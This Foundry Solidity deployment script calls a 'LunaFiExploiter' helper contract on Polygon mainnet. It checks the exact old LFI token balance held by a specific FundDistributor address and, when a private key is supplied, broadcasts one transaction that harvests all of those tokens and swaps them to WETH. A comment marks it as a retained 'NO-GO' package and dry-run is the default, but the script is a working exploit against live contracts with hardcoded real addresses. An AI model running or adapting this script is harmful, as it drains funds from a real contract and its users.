// SPDX-License-Identifier: MIT
pragma solidity 0.8.20;

import "forge-std/Script.sol";
import "forge-std/console2.sol";
import {LunaFiExploiter, IERC20, IUniPair} from "../src/LunaFiExploiter.sol";

/// @notice Phase 2 (NO-GO package retained for auditability): harvest all old LFI and sell to WETH
///         in one atomic transaction from the deployed helper. Dry-run is default.
contract HarvestAndSellScript is Script {
    address constant OLD_LFI = 0xCa7BF3C514d412AC12D10Eff302301A81153F557;
    address constant WETH = 0x7ceB23fD6bC0adD59E62ac25578270cFf1b9f619;
    address constant PAIR = 0x72CF5ee9ee918a529b25BBcB0372594008178535;
    address constant FUND = 0xE6B19e6F421c8a30315C664eE2669470faA43BA4;
    address constant FALLBACK_SENDER = 0x000000000000000000000000000000000000c0DE;

    function run() external {
        require(block.chainid == 137, "wrong chain id: expected Polygon 137");
        address exploiterAddr = vm.envAddress("EXPLOITER");
        require(exploiterAddr.code.length > 0, "preflight: EXPLOITER has no code");
        LunaFiExploiter exploiter = LunaFiExploiter(exploiterAddr);

        require(!exploiter.executed(), "preflight: already executed");
        require(exploiter.expectedAmount() == 788835094669492672832545, "preflight: unexpected expectedAmount");
        require(IERC20(OLD_LFI).balanceOf(FUND) == exploiter.expectedAmount(), "preflight: FundDistributor balance changed");
        uint256 minWethOut = vm.envOr("MIN_WETH_OUT", uint256(2800000000000000));
        (uint112 r0, uint112 r1, ) = IUniPair(PAIR).getReserves();
        uint256 quote = (exploiter.expectedAmount() * 9970 * uint256(r0)) / (uint256(r1) * 10000 + exploiter.expectedAmount() * 9970);

        uint256 pk = vm.envOr("PRIVATE_KEY", uint256(0));
        address sender;
        if (pk != 0) {
            sender = vm.addr(pk);
            require(sender == exploiter.owner(), "broadcast sender must be helper owner");
            require(sender.balance >= 0.15 ether, "sender needs >=0.15 POL for phase2 gas at 280 gwei");
        } else {
            sender = vm.envOr("SENDER", exploiter.owner());
        }

        console2.log("chainid", block.chainid);
        console2.log("exploiter", exploiterAddr);
        console2.log("owner", exploiter.owner());
        console2.log("sender", sender);
        console2.log("sender POL balance (wei)", sender.balance);
        console2.log("expected old LFI", exploiter.expectedAmount());
        console2.log("quoted WETH out", quote);
        console2.log("minWethOut", minWethOut);

        if (pk == 0) {
            // Simulation only: fund locally if the impersonated owner has no gas.
            console2.log("NOTE: dry-run simulation funds owner locally with vm.deal");
            vm.deal(sender, 10 ether);
            vm.startBroadcast(sender);
        } else {
            vm.startBroadcast(pk);
        }
        exploiter.executeHarvestAndSell(minWethOut);
        vm.stopBroadcast();

        console2.log("harvest+swap simulated/broadcast; expected WETH", quote);
    }
}
